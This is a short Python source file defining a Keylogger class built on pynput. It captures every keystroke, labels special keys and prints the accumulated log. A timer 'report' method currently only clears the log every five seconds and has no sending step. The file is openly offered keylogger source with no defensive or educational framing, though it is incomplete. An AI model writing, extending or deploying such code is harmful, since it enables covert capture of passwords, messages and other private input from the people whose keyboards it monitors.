import pynput.keyboard
import threading


class Keylogger:

    def __init__(self):
        self.log = ""
        self.request_shutdown = False
        self.timer = None

    def pressed_key(self, key):
        try:
            self.log += str(key.char)

        except AttributeError:
            special_keys = {key.space: " ", key.backspace: " Backspace ", key.enter: " Enter ", key.shift: " Shift ", key.ctrl: " Ctrl ", key.alt: " Alt "}

            if key in special_keys:
                self.log += special_keys[key]
            else:
                self.log += " " + str(key) + " "

        print(self.log)

    def report(self):
        self.log = ""

        if not self.request_shutdown:
            self.timer = threading.Timer(5, self.report)
            self.timer.start()

    def shutdown(self):
        self.request_shutdown = True

        if self.timer:
            self.timer.cancel()

    def start(self):
        keyboard_listener = pynput.keyboard.Listener(on_press=self.pressed_key)

        with keyboard_listener:
            self.report()
            keyboard_listener.join()
